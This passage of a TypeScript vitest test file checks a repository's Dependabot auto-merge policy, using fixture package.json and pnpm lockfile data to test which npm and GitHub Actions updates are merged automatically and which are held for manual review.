import { describe, expect, it } from 'vitest';
import {
  ALLOWED_GITHUB_ACTION_REPOS,
  collectUpdatedActionTagRefs,
  DEPENDABOT_LOGIN,
  type DependabotPrCommit,
  type DependabotPrMeta,
  detectUpdatedNpmPackages,
  evaluateDependabotPolicy,
  evaluateGithubActionsDiff,
  isManualNpmPackage,
  MANUAL_NPM_EXACT,
  MANUAL_NPM_PREFIXES,
  parseActionTagVersion,
  parseStrictSemver,
  stripPeerSuffix,
  type WorkflowFileDiff,
} from './dependabot-policy.mjs';
import { SYNCED_PACKAGE_NAMES } from './skill-sync-manifest.mjs';

const REPO = 'rymetry/e2e-zero-to-hero';
const SHA_1 = '1111111111111111111111111111111111111111';
const SHA_2 = '2222222222222222222222222222222222222222';
const SHA_3 = '3333333333333333333333333333333333333333';
const SHA_4 = '4444444444444444444444444444444444444444';

const INTEGRITY_ASTRO_1 = 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=';
const INTEGRITY_ASTRO_2 = 'sha512-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=';
const INTEGRITY_SHARP_1 = 'sha512-CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC=';
const INTEGRITY_SHARP_2 = 'sha512-DDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDD=';
const INTEGRITY_MUTATOR_1 =
  'sha512-EEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEEE=';
const INTEGRITY_MUTATOR_2 =
  'sha512-FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF=';
const INTEGRITY_E2E_1 = 'sha512-GGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGGG=';
const INTEGRITY_E2E_2 = 'sha512-HHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHHH=';
const INTEGRITY_CORE_1 = 'sha512-IIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIIII=';
const INTEGRITY_CORE_2 = 'sha512-JJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJJ=';
const INTEGRITY_WEB_1 = 'sha512-KKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKKK=';
const INTEGRITY_WEB_2 = 'sha512-LLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLLL=';
const INTEGRITY_VITEST_1 =
  'sha512-MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM=';
const INTEGRITY_VITEST_2 =
  'sha512-NNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNNN=';
const INTEGRITY_TYPES_1 = 'sha512-OOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOOO=';
const INTEGRITY_TYPES_2 = 'sha512-PPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPP=';
const INTEGRITY_WRANGLER_1 =
  'sha512-QQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQ=';
const INTEGRITY_WRANGLER_2 =
  'sha512-RRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRRR=';

function makePr(overrides: Partial<DependabotPrMeta> = {}): DependabotPrMeta {
  return {
    state: 'open',
    draft: false,
    baseRef: 'main',
    headRepoFullName: REPO,
    user: { login: DEPENDABOT_LOGIN, type: 'Bot' },
    commitsCount: 1,
    headSha: SHA_1,
    ...overrides,
  };
}

function makeCommit(
  overrides: Partial<DependabotPrCommit> = {},
): DependabotPrCommit {
  return {
    sha: SHA_1,
    authorLogin: DEPENDABOT_LOGIN,
    authorType: 'Bot',
    committerLogin: 'web-flow',
    verified: true,
    verificationReason: 'valid',
    ...overrides,
  };
}

function makeBasePackageJson() {
  return {
    name: 'e2e-zero-to-hero',
    private: true,
    type: 'module',
    packageManager: 'pnpm@10.8.0',
    scripts: {
      build: 'astro build',
      test: 'vitest run',
    },
    pnpm: {
      onlyBuiltDependencies: ['esbuild', 'sharp', 'workerd'],
    },
    dependencies: {
      astro: '^7.4.13',
      sharp: '^0.35.6',
    },
    devDependencies: {
      '@e2e-dev/core': '0.26.1',
      '@e2e-dev/web': '0.17.2',
      '@mizchi/mutator': '0.5.5',
      '@types/node': '^26',
      e2e: '0.26.1',
      vitest: '^5',
    },
  };
}

function makeBaseLockfile() {
  return {
    lockfileVersion: '9.0',
    settings: {
      autoInstallPeers: true,
      excludeLinksFromLockfile: false,
    },
    importers: {
      '.': {
        dependencies: {
          astro: {
            specifier: '^7.4.13',
            version: '7.4.13(@types/node@26.6.10)(vite@8.4.0)',
          },
          sharp: {
            specifier: '^0.35.6',
            version: '0.35.6(@types/node@26.6.10)',
          },
        },
        devDependencies: {
          '@e2e-dev/core': {
            specifier: '0.26.1',
            version: '0.26.1',
          },
          '@e2e-dev/web': {
            specifier: '0.17.2',
            version: '0.17.2(@e2e-dev/core@0.26.1)(e2e@0.26.1)',
          },
          '@mizchi/mutator': {
            specifier: '0.5.5',
            version:
              '0.5.5(vite@8.4.0(@types/node@26.6.10))(vitest@5.1.1(vite@8.4.0))',
          },
          '@types/node': {
            specifier: '^26',
            version: '26.6.10',
          },
          e2e: {
            specifier: '0.26.1',
            version: '0.26.1',
          },
          vitest: {
            specifier: '^5',
            version: '5.1.1(@types/node@26.6.10)(vite@8.4.0)',
          },
        },
      },
    },
    packages: {
      'astro@7.4.13': { resolution: { integrity: INTEGRITY_ASTRO_1 } },
      'sharp@0.35.6': { resolution: { integrity: INTEGRITY_SHARP_1 } },
      '@e2e-dev/core@0.26.1': { resolution: { integrity: INTEGRITY_CORE_1 } },
      '@e2e-dev/web@0.17.2': { resolution: { integrity: INTEGRITY_WEB_1 } },
      '@mizchi/mutator@0.5.5': {
        resolution: { integrity: INTEGRITY_MUTATOR_1 },
      },
      '@types/node@26.6.10': { resolution: { integrity: INTEGRITY_TYPES_1 } },
      'e2e@0.26.1': { resolution: { integrity: INTEGRITY_E2E_1 } },
      'vitest@5.1.1': { resolution: { integrity: INTEGRITY_VITEST_1 } },
    },
    snapshots: {
      '@mizchi/mutator@0.5.5(vite@8.4.0(@types/node@26.6.10))(vitest@5.1.1(vite@8.4.0))':
        {},
    },
  };
}

function makeAstroPatchFixture() {
  const basePackageJson = makeBasePackageJson();
  const headPackageJson = structuredClone(basePackageJson);
  headPackageJson.dependencies.astro = '^7.4.14';

  const baseLockfile = makeBaseLockfile();
  const headLockfile = structuredClone(baseLockfile);
  headLockfile.importers['.'].dependencies.astro = {
    specifier: '^7.4.14',
    version: '7.4.14(@types/node@26.6.10)(vite@8.4.2)',
  };
  const headPackages = headLockfile.packages as Record<
    string,
    { resolution: { integrity: string } }
  >;
  delete headPackages['astro@7.4.13'];
  headPackages['astro@7.4.14'] = {
    resolution: { integrity: INTEGRITY_ASTRO_2 },
  };

  return { basePackageJson, headPackageJson, baseLockfile, headLockfile };
}

describe('constants and version helpers', () => {
  it('includes all synced packages and manual prefixes in manual package lists', () => {
    expect(DEPENDABOT_LOGIN).toBe('dependabot[bot]');
    expect(MANUAL_NPM_EXACT).toContain('e2e');
    expect(MANUAL_NPM_EXACT).toContain('@mizchi/mutator');
    for (const pkg of SYNCED_PACKAGE_NAMES) {
      expect(MANUAL_NPM_EXACT).toContain(pkg);
      expect(isManualNpmPackage(pkg)).toBe(true);
    }
    expect(MANUAL_NPM_EXACT).not.toContain('wrangler');
    expect(MANUAL_NPM_PREFIXES).toEqual(['@e2e-dev/']);
    expect(ALLOWED_GITHUB_ACTION_REPOS).toEqual([
      'actions/checkout',
      'actions/setup-node',
      'actions/upload-artifact',
      'actions/download-artifact',
      'pnpm/action-setup',
    ]);
  });

  it('classifies manual npm packages including prefixes and overrides', () => {
    expect(isManualNpmPackage('e2e')).toBe(true);
    expect(isManualNpmPackage('@mizchi/mutator')).toBe(true);
    expect(isManualNpmPackage('@e2e-dev/core')).toBe(true);
    expect(isManualNpmPackage('@e2e-dev/web')).toBe(true);
    expect(isManualNpmPackage('@e2e-dev/mobile')).toBe(true);
    expect(isManualNpmPackage('astro')).toBe(false);
    expect(isManualNpmPackage('wrangler')).toBe(false);
    expect(isManualNpmPackage('@e2e-dev-other/pkg')).toBe(false);
    expect(isManualNpmPackage('')).toBe(false);
    expect(isManualNpmPackage(null as unknown as string)).toBe(false);
    expect(isManualNpmPackage('sharp', ['sharp'])).toBe(true);
    expect(isManualNpmPackage('astro', ['sharp'])).toBe(false);
  });

  it('strips pnpm peer suffixes using ( or _ delimiters', () => {
    expect(
      stripPeerSuffix(
        '0.5.5(vite@8.4.2(@types/node@26.6.11))(vitest@5.1.2(vite@8.4.2))',
      ),
    ).toBe('0.5.5');
    expect(stripPeerSuffix('0.5.5_vite@8.4.2')).toBe('0.5.5');
    expect(stripPeerSuffix('26.6.11')).toBe('26.6.11');
    expect(stripPeerSuffix('(vite@8.4.2)')).toBe('');
    expect(stripPeerSuffix('')).toBe('');
    expect(stripPeerSuffix(undefined)).toBe('');
  });

  it('parses strict semver M.m.p only and rejects prerelease, build, and leading zeros', () => {
    expect(parseStrictSemver('0.0.0')).toEqual({
      major: 0,
      minor: 0,
      patch: 0,
    });
    expect(parseStrictSemver('0.35.6')).toEqual({
      major: 0,
      minor: 35,
      patch: 6,
    });
    expect(parseStrictSemver('10.20.30')).toEqual({
      major: 10,
      minor: 20,
      patch: 30,
    });

    for (const invalid of [
      '01.2.3',
      '1.02.3',
      '1.2.03',
      '1.2.3-rc.1',
      '1.2.3+build.1',
      'v1.2.3',
      '1.2',
      '1',
      '',
      null,
    ]) {
      expect(parseStrictSemver(invalid)).toBeNull();
    }
  });

  it('parses GitHub Action tag versions vM, vM.m, vM.m.p and rejects prereleases', () => {
    expect(parseActionTagVersion('v7.0.1')).toEqual({
      major: 7,
      minor: 0,
      patch: 1,
    });
    expect(parseActionTagVersion('v7.2')).toEqual({
      major: 7,
      minor: 2,
      patch: 0,
    });
    expect(parseActionTagVersion('v7')).toEqual({
      major: 7,
      minor: 0,
      patch: 0,
    });
    expect(parseActionTagVersion('v10.20.30')).toEqual({
      major: 10,
      minor: 20,
      patch: 30,
    });
    expect(parseActionTagVersion('v0.1.0')).toEqual({
      major: 0,
      minor: 1,
      patch: 0,
    });

    for (const invalid of [
      'v7.0.1-rc.1',
      'v7.0.1+meta',
      '7.0.1',
      'xv7.0.1',
      'v7x.0.1',
      'v7.1x.0',
      'v07.0.1',
      'v7.01.0',
      'v7.0.01',
      'v7.0.1.2',
      'v',
      '',
      123,
    ]) {
      expect(parseActionTagVersion(invalid)).toBeNull();
    }
  });
});

describe('npm updates and peer resolution', () => {
  it('allows a patch update when only the peer suffix changes for @mizchi/mutator', () => {
    const fixture = makeAstroPatchFixture();
    fixture.headLockfile.importers['.'].devDependencies['@mizchi/mutator'] = {
      specifier: '0.5.5',
      version:
        '0.5.5(vite@8.4.2(@types/node@26.6.10))(vitest@5.1.1(vite@8.4.2))',
    };
    fixture.headLockfile.snapshots = {
      '@mizchi/mutator@0.5.5(vite@8.4.2(@types/node@26.6.10))(vitest@5.1.1(vite@8.4.2))':
        {},
    } as unknown as typeof fixture.headLockfile.snapshots;

    const detected = detectUpdatedNpmPackages(fixture);
    expect(detected).toEqual({
      ok: true,
      code: 'OK',
      message: 'npm 更新の解析が完了しました',
      updatedPackages: [
        {
          name: 'astro',
          prevVersion: '7.4.13',
          nextVersion: '7.4.14',
          updateType: 'patch',
          isManual: false,
          isSynced: false,
        },
      ],
      syncedPackages: [],
      hasManualPackage: false,
      hasMajorUpdate: false,
      manualDependencyTouched: false,
    });

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(policy).toEqual({
      eligible: true,
      reasonCode: 'ELIGIBLE_NPM',
      message: '許可された npm 非メジャー更新のため自動マージ対象です',
      ecosystem: 'npm',
      updatedPackages: detected.updatedPackages,
      syncedPackages: [],
      requiresManualReview: false,
    });
  });

  it('allows 0.x minor update (sharp 0.35.6 -> 0.36.0) as minor', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    headPackageJson.dependencies.sharp = '^0.36.0';

    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].dependencies.sharp = {
      specifier: '^0.36.0',
      version: '0.36.0(@types/node@26.6.10)',
    };
    const headPackages = headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['sharp@0.35.6'];
    headPackages['sharp@0.36.0'] = {
      resolution: { integrity: INTEGRITY_SHARP_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(policy.eligible).toBe(true);
    expect(policy.reasonCode).toBe('ELIGIBLE_NPM');
    expect(policy.requiresManualReview).toBe(false);
    expect(policy.updatedPackages).toEqual([
      {
        name: 'sharp',
        prevVersion: '0.35.6',
        nextVersion: '0.36.0',
        updateType: 'minor',
        isManual: false,
        isSynced: false,
      },
    ]);
  });

  it('allows lockfile-only bump for ^5 / ^26 specifiers without package.json change', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].devDependencies['@types/node'] = {
      specifier: '^26',
      version: '26.6.11',
    };
    headLockfile.importers['.'].devDependencies.vitest = {
      specifier: '^5',
      version: '5.2.0(@types/node@26.6.11)(vite@8.4.0)',
    };
    const headPackages = headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['@types/node@26.6.10'];
    delete headPackages['vitest@5.1.1'];
    headPackages['@types/node@26.6.11'] = {
      resolution: { integrity: INTEGRITY_TYPES_2 },
    };
    headPackages['vitest@5.2.0'] = {
      resolution: { integrity: INTEGRITY_VITEST_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(policy.eligible).toBe(true);
    expect(policy.reasonCode).toBe('ELIGIBLE_NPM');
    expect(policy.updatedPackages).toEqual([
      {
        name: '@types/node',
        prevVersion: '26.6.10',
        nextVersion: '26.6.11',
        updateType: 'patch',
        isManual: false,
        isSynced: false,
      },
      {
        name: 'vitest',
        prevVersion: '5.1.1',
        nextVersion: '5.2.0',
        updateType: 'minor',
        isManual: false,
        isSynced: false,
      },
    ]);
  });

  it('allows root devDependencies wrangler patch and minor updates as auto-mergeable', () => {
    for (const [nextVersion, expectedType] of [
      ['4.171.1', 'patch'],
      ['4.172.0', 'minor'],
    ] as const) {
      const basePackageJson = {
        ...makeBasePackageJson(),
        devDependencies: {
          ...makeBasePackageJson().devDependencies,
          wrangler: '^4.171.0',
        },
      };
      const headPackageJson = structuredClone(basePackageJson);
      headPackageJson.devDependencies.wrangler = `^${nextVersion}`;

      const baseLockfile = makeBaseLockfile();
      (
        baseLockfile.importers['.'].devDependencies as Record<
          string,
          { specifier: string; version: string }
        >
      ).wrangler = {
        specifier: '^4.171.0',
        version: '4.171.0(@types/node@26.6.10)',
      };
      (
        baseLockfile.packages as Record<
          string,
          { resolution: { integrity: string } }
        >
      )['wrangler@4.171.0'] = {
        resolution: { integrity: INTEGRITY_WRANGLER_1 },
      };

      const headLockfile = structuredClone(baseLockfile);
      (
        headLockfile.importers['.'].devDependencies as Record<
          string,
          { specifier: string; version: string }
        >
      ).wrangler = {
        specifier: `^${nextVersion}`,
        version: `${nextVersion}(@types/node@26.6.10)`,
      };
      const headPackages = headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >;
      delete headPackages['wrangler@4.171.0'];
      headPackages[`wrangler@${nextVersion}`] = {
        resolution: { integrity: INTEGRITY_WRANGLER_2 },
      };

      const policy = evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: {
          basePackageJson,
          headPackageJson,
          baseLockfile,
          headLockfile,
        },
      });
      expect(policy).toEqual({
        eligible: true,
        reasonCode: 'ELIGIBLE_NPM',
        message: '許可された npm 非メジャー更新のため自動マージ対象です',
        ecosystem: 'npm',
        updatedPackages: [
          {
            name: 'wrangler',
            prevVersion: '4.171.0',
            nextVersion,
            updateType: expectedType,
            isManual: false,
            isSynced: false,
          },
        ],
        syncedPackages: [],
        requiresManualReview: false,
      });
    }
  });

  it('rejects .github/wrangler/ updates as manual review while distinguishing sibling directories', () => {
    const fixture = makeAstroPatchFixture();

    for (const changedFiles of [
      ['.github/wrangler/package.json', '.github/wrangler/pnpm-lock.yaml'],
      ['.github/wrangler'],
      ['package.json', '.github/wrangler/package.json'],
    ]) {
      const policy = evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles,
        repoFullName: REPO,
        ecosystemData: fixture,
      });
      expect(policy).toEqual({
        eligible: false,
        reasonCode: 'DEPLOY_WRANGLER_DIR_CHANGED',
        message: '配信用 Wrangler (.github/wrangler/) の更新は手動確認対象です',
        ecosystem: 'npm',
        updatedPackages: [],
        syncedPackages: [],
        requiresManualReview: true,
      });
    }

    const sibling = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['.github/wrangler-other/package.json'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(sibling.eligible).toBe(false);
    expect(sibling.reasonCode).toBe('UNSUPPORTED_CHANGED_FILES');
    expect(sibling.ecosystem).toBe('unknown');
  });

  it('allows repos that only have devDependencies (no dependencies section)', () => {
    const basePackageJson = {
      name: 'dev-only',
      devDependencies: { '@types/node': '^26' },
    };
    const headPackageJson = structuredClone(basePackageJson);
    const baseLockfile = {
      lockfileVersion: '9.0',
      settings: { autoInstallPeers: true },
      importers: {
        '.': {
          devDependencies: {
            '@types/node': { specifier: '^26', version: '26.6.10' },
          },
        },
      },
      packages: {
        '@types/node@26.6.10': {
          resolution: { integrity: INTEGRITY_TYPES_1 },
        },
      },
    };
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].devDependencies['@types/node'].version =
      '26.6.11';
    headLockfile.packages = {
      '@types/node@26.6.11': { resolution: { integrity: INTEGRITY_TYPES_2 } },
    } as unknown as typeof headLockfile.packages;

    const detected = detectUpdatedNpmPackages({
      basePackageJson,
      headPackageJson,
      baseLockfile,
      headLockfile,
    });
    expect(detected.ok).toBe(true);
    expect(detected.updatedPackages).toHaveLength(1);
    expect(detected.updatedPackages[0].name).toBe('@types/node');
  });

  it('rejects @mizchi/mutator update as manual review and lists it in syncedPackages', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    headPackageJson.devDependencies['@mizchi/mutator'] = '0.5.7';

    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].devDependencies['@mizchi/mutator'] = {
      specifier: '0.5.7',
      version: '0.5.7(vite@8.4.0(@types/node@26.6.10))',
    };
    const headPackages = headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['@mizchi/mutator@0.5.5'];
    headPackages['@mizchi/mutator@0.5.7'] = {
      resolution: { integrity: INTEGRITY_MUTATOR_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
    expect(policy.requiresManualReview).toBe(true);
    expect(policy.syncedPackages).toEqual(['@mizchi/mutator']);
  });

  it('rejects e2e group PR as manual review and lists only e2e in syncedPackages (not @e2e-dev/*)', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    headPackageJson.devDependencies.e2e = '0.26.2';
    headPackageJson.devDependencies['@e2e-dev/core'] = '0.26.2';
    headPackageJson.devDependencies['@e2e-dev/web'] = '0.17.3';

    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].devDependencies.e2e = {
      specifier: '0.26.2',
      version: '0.26.2',
    };
    headLockfile.importers['.'].devDependencies['@e2e-dev/core'] = {
      specifier: '0.26.2',
      version: '0.26.2',
    };
    headLockfile.importers['.'].devDependencies['@e2e-dev/web'] = {
      specifier: '0.17.3',
      version: '0.17.3(@e2e-dev/core@0.26.2)(e2e@0.26.2)',
    };
    const headPackages = headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['e2e@0.26.1'];
    delete headPackages['@e2e-dev/core@0.26.1'];
    delete headPackages['@e2e-dev/web@0.17.2'];
    headPackages['e2e@0.26.2'] = {
      resolution: { integrity: INTEGRITY_E2E_2 },
    };
    headPackages['@e2e-dev/core@0.26.2'] = {
      resolution: { integrity: INTEGRITY_CORE_2 },
    };
    headPackages['@e2e-dev/web@0.17.3'] = {
      resolution: { integrity: INTEGRITY_WEB_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
    expect(policy.requiresManualReview).toBe(true);
    expect(policy.syncedPackages).toEqual(['e2e']);
    expect(policy.updatedPackages).toEqual([
      {
        name: '@e2e-dev/core',
        prevVersion: '0.26.1',
        nextVersion: '0.26.2',
        updateType: 'patch',
        isManual: true,
        isSynced: false,
      },
      {
        name: '@e2e-dev/web',
        prevVersion: '0.17.2',
        nextVersion: '0.17.3',
        updateType: 'patch',
        isManual: true,
        isSynced: false,
      },
      {
        name: 'e2e',
        prevVersion: '0.26.1',
        nextVersion: '0.26.2',
        updateType: 'patch',
        isManual: true,
        isSynced: true,
      },
    ]);
  });

  it('rejects @e2e-dev/core standalone update with empty syncedPackages', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    headPackageJson.devDependencies['@e2e-dev/core'] = '0.26.2';

    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    headLockfile.importers['.'].devDependencies['@e2e-dev/core'] = {
      specifier: '0.26.2',
      version: '0.26.2',
    };
    const headPackages = headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['@e2e-dev/core@0.26.1'];
    headPackages['@e2e-dev/core@0.26.2'] = {
      resolution: { integrity: INTEGRITY_CORE_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
    expect(policy.syncedPackages).toEqual([]);
  });

  it('rejects group PR mixing regular package with manual synced packages and sorts syncedPackages', () => {
    const fixture = makeAstroPatchFixture();
    fixture.headPackageJson.devDependencies.e2e = '0.26.2';
    fixture.headPackageJson.devDependencies['@mizchi/mutator'] = '0.5.7';
    fixture.headLockfile.importers['.'].devDependencies.e2e = {
      specifier: '0.26.2',
      version: '0.26.2',
    };
    fixture.headLockfile.importers['.'].devDependencies['@mizchi/mutator'] = {
      specifier: '0.5.7',
      version: '0.5.7',
    };
    const headPackages = fixture.headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['e2e@0.26.1'];
    delete headPackages['@mizchi/mutator@0.5.5'];
    headPackages['e2e@0.26.2'] = {
      resolution: { integrity: INTEGRITY_E2E_2 },
    };
    headPackages['@mizchi/mutator@0.5.7'] = {
      resolution: { integrity: INTEGRITY_MUTATOR_2 },
    };

    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
    expect(policy.syncedPackages).toEqual(['@mizchi/mutator', 'e2e']);
  });

  it('respects manualOverrides for otherwise auto-mergeable packages', () => {
    const fixture = makeAstroPatchFixture();
    const policy = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
      manualOverrides: ['astro'],
    });
    expect(policy.eligible).toBe(false);
    expect(policy.reasonCode).toBe('MANUAL_REVIEW_PACKAGE');
    expect(policy.requiresManualReview).toBe(true);
  });

  it('rejects major updates including 0.x -> 1.0.0 and 7.x -> 8.0.0', () => {
    const fixture = makeAstroPatchFixture();
    fixture.headPackageJson.dependencies.astro = '^8.0.0';
    fixture.headLockfile.importers['.'].dependencies.astro = {
      specifier: '^8.0.0',
      version: '8.0.0',
    };
    const headPackages = fixture.headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete headPackages['astro@7.4.14'];
    headPackages['astro@8.0.0'] = {
      resolution: { integrity: INTEGRITY_ASTRO_2 },
    };

    const major7to8 = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(major7to8.eligible).toBe(false);
    expect(major7to8.reasonCode).toBe('MAJOR_NPM_UPDATE');
    expect(major7to8.requiresManualReview).toBe(true);

    const zeroToOne = makeAstroPatchFixture();
    zeroToOne.headPackageJson.dependencies.astro = '^7.4.13';
    zeroToOne.headLockfile.importers['.'].dependencies.astro = structuredClone(
      zeroToOne.baseLockfile.importers['.'].dependencies.astro,
    );
    const zPackages = zeroToOne.headLockfile.packages as Record<
      string,
      { resolution: { integrity: string } }
    >;
    delete zPackages['astro@7.4.14'];
    zPackages['astro@7.4.13'] = {
      resolution: { integrity: INTEGRITY_ASTRO_1 },
    };
    zeroToOne.headPackageJson.dependencies.sharp = '^1.0.0';
    zeroToOne.headLockfile.importers['.'].dependencies.sharp = {
      specifier: '^1.0.0',
      version: '1.0.0',
    };
    delete zPackages['sharp@0.35.6'];
    zPackages['sharp@1.0.0'] = {
      resolution: { integrity: INTEGRITY_SHARP_2 },
    };

    const major0to1 = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: zeroToOne,
    });
    expect(major0to1.eligible).toBe(false);
    expect(major0to1.reasonCode).toBe('MAJOR_NPM_UPDATE');
  });

  it('rejects npm downgrades, same-version specifier changes, and prereleases', () => {
    for (const [nextSpecifier, nextVersion] of [
      ['^7.4.12', '7.4.12'],
      ['^7.3.99', '7.3.99'],
      ['^6.9.9', '6.9.9'],
      ['^7.4.14', '7.4.13'],
      ['^7.5.0-beta.1', '7.5.0-beta.1'],
    ]) {
      const fixture = makeAstroPatchFixture();
      fixture.headPackageJson.dependencies.astro = nextSpecifier;
      fixture.headLockfile.importers['.'].dependencies.astro = {
        specifier: nextSpecifier,
        version: nextVersion,
      };
      const headPackages = fixture.headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >;
      headPackages[`astro@${nextVersion}`] = {
        resolution: { integrity: INTEGRITY_ASTRO_2 },
      };

      const result = evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: fixture,
      });
      expect(result.eligible).toBe(false);
      expect(result.reasonCode).toBe('INVALID_SEMVER_PROGRESSION');
    }
  });

  it('rejects transitive-only lockfile updates with no direct dependency version change', () => {
    const basePackageJson = makeBasePackageJson();
    const headPackageJson = structuredClone(basePackageJson);
    const baseLockfile = makeBaseLockfile();
    const headLockfile = structuredClone(baseLockfile);
    (
      headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >
    )['transitive@1.0.1'] = {
      resolution: { integrity: INTEGRITY_ASTRO_2 },
    };

    const result = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: {
        basePackageJson,
        headPackageJson,
        baseLockfile,
        headLockfile,
      },
    });
    expect(result.eligible).toBe(false);
    expect(result.reasonCode).toBe('NO_DIRECT_NPM_UPDATES');
  });

  it('flags manualDependencyTouched when packages: adds, removes, or alters a manual package', () => {
    const added = makeAstroPatchFixture();
    (
      added.headLockfile.packages as Record<
        string,
        { resolution: { integrity: string } }
      >
    )['@e2e-dev/mobile@0.1.0'] = {
      resolution: { integrity: INTEGRITY_CORE_2 },
    };
    const addedResult = detectUpdatedNpmPackages(added);
    expect(addedResult.ok).toBe(true);
